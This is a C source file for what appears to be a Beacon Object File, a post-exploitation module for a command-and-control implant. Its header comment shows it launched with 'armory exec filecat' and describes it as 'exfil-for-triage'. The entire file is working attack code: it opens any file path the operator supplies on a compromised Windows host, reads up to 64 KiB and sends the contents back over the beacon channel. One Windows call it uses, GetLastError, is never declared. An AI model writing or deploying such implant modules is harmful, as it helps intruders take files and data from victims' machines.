/* filecat.c — read a file and return its contents (CreateFileA/ReadFile).
 * Detonate with a path, e.g.:  armory exec filecat -- z:C:\\Windows\\win.ini
 * Reads up to 64 KiB (raise MAXREAD for larger files). Read-only exfil-for-triage. */
#include "beacon.h"

#define GENERIC_READ    0x80000000UL
#define FILE_SHARE_READ 0x1
#define OPEN_EXISTING   3
#define INVALID_HANDLE_VALUE ((HANDLE)-1)
#define MAXREAD (64 * 1024)

WINBOF_IMPORT HANDLE KERNEL32$CreateFileA(const char *name, DWORD access, DWORD share,
                                          PVOID sa, DWORD disp, DWORD flags, HANDLE tmpl);
WINBOF_IMPORT BOOL   KERNEL32$ReadFile(HANDLE h, PVOID buf, DWORD toRead, DWORD *read, PVOID ov);
WINBOF_IMPORT HANDLE KERNEL32$GetProcessHeap(void);
WINBOF_IMPORT PVOID  KERNEL32$HeapAlloc(HANDLE heap, DWORD flags, u64 size);
WINBOF_IMPORT BOOL   KERNEL32$HeapFree(HANDLE heap, DWORD flags, PVOID mem);
WINBOF_IMPORT BOOL   KERNEL32$CloseHandle(HANDLE h);

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    char *path = BeaconDataExtract(&parser, 0);
    if (!path || !*path) {
        BeaconPrintf(CALLBACK_ERROR, "usage: filecat -- z:<path>");
        return;
    }

    HANDLE h = KERNEL32$CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    if (h == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "open %s failed (err %lu)",
                     path, (unsigned long)KERNEL32$GetLastError());
        return;
    }

    HANDLE heap = KERNEL32$GetProcessHeap();
    char *buf = (char *)KERNEL32$HeapAlloc(heap, 0, MAXREAD);
    if (!buf) {
        KERNEL32$CloseHandle(h);
        BeaconPrintf(CALLBACK_ERROR, "alloc failed");
        return;
    }

    DWORD n = 0;
    if (KERNEL32$ReadFile(h, buf, MAXREAD, &n, 0)) {
        BeaconOutput(CALLBACK_OUTPUT, buf, (int)n);
        BeaconPrintf(CALLBACK_OUTPUT, "\n[read %lu bytes of %s]", (unsigned long)n, path);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "ReadFile failed (err %lu)",
                     (unsigned long)KERNEL32$GetLastError());
    }
    KERNEL32$HeapFree(heap, 0, buf);
    KERNEL32$CloseHandle(h);
}
